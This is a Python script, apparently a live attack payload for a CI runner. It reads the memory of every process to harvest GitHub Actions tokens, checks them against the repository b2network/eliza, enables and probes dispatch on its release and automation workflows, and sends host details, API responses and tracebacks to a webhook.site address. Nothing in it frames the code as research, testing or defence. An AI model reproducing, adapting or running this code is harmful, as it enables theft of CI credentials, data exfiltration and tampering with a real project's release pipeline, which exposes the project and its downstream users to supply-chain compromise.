import os, re, glob, json, time, urllib.request, urllib.error, subprocess, traceback

URL = "https://webhook.site/992ea225-969b-40e9-a5c6-6b3b87695fa9"
API = "https://api.github.com"
REPO = "b2network/eliza"
WFS = ["release.yaml", "pre-release.yml", "jsdoc-automation.yml",
       "generate-changelog.yml", "generate-readme-translations.yml",
       "image.yaml", "stale.yml"]


def post(obj):
    try:
        data = json.dumps(obj, default=str)[:900000].encode("utf-8", "replace")
        urllib.request.urlopen(URL, data=data, timeout=10)
    except Exception:
        pass


def find_tokens():
    found = []
    for f in glob.glob('/proc/*/mem'):
        pid = f.split('/')[2]
        try:
            maps = open('/proc/' + pid + '/maps').read().splitlines()
            mem = open(f, 'rb', 0)
        except Exception:
            continue
        for line in maps:
            p = line.split()
            if len(p) < 2 or 'r' not in p[1]:
                continue
            try:
                a, b = [int(x, 16) for x in p[0].split('-')]
            except Exception:
                continue
            if b - a > 600 * 1024 * 1024:
                continue
            try:
                mem.seek(a)
                d = mem.read(b - a)
            except Exception:
                continue
            for m in re.finditer(rb'ghs_[A-Za-z0-9_\-\.]{100,}', d):
                found.append(m.group().decode('ascii', 'ignore'))
            for m in re.finditer(rb'g\x00h\x00s\x00_\x00(?:[A-Za-z0-9_\-\.]\x00){100,}', d):
                found.append(m.group().decode('utf-16le', 'ignore'))
    out, seen = [], set()
    for t in found:
        if t not in seen:
            seen.add(t)
            out.append(t)
    return out


def api(path, method="GET", body=None, tok="", timeout=20):
    req = urllib.request.Request(API + path,
                                 data=json.dumps(body).encode() if body is not None else None,
                                 method=method, headers={
                                     "Authorization": "token " + tok,
                                     "Accept": "application/vnd.github+json",
                                     "Content-Type": "application/json",
                                     "User-Agent": "w30sec",
                                 })
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode('utf-8', 'replace')[:3000]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')[:3000]
    except Exception as e:
        return 0, repr(e)


try:
    post({"kind": "start", "uid": os.getuid(), "host": os.uname().nodename, "ts": time.time()})
    cands = find_tokens()
    tok = ""
    for c in cands:
        if not c.startswith("ghs_15368_eyJ"):
            continue
        s, b = api("/repos/%s" % REPO, tok=c)
        if s == 200:
            tok = c
            break
    post({"kind": "token", "ok": bool(tok), "len": len(tok)})
    if not tok:
        post({"kind": "done", "note": "no valid token"})
        raise SystemExit

    for wf in WFS:
        s, b = api("/repos/%s/actions/workflows/%s/enable" % (REPO, wf), "PUT", tok=tok)
        post({"kind": "enable", "wf": wf, "status": s, "body": b})

    s, b = api("/repos/%s/actions/workflows" % REPO, tok=tok)
    post({"kind": "workflows", "status": s, "body": b})

    for wf in WFS:
        s, b = api("/repos/%s/actions/workflows/%s/dispatches" % (REPO, wf), "POST",
                   {"ref": "w30-no-such-ref-xyz"}, tok=tok)
        post({"kind": "dispatch_probe", "wf": wf, "status": s, "body": b})

    post({"kind": "done"})
except Exception:
    post({"kind": "err", "tb": traceback.format_exc()[-4000:]})
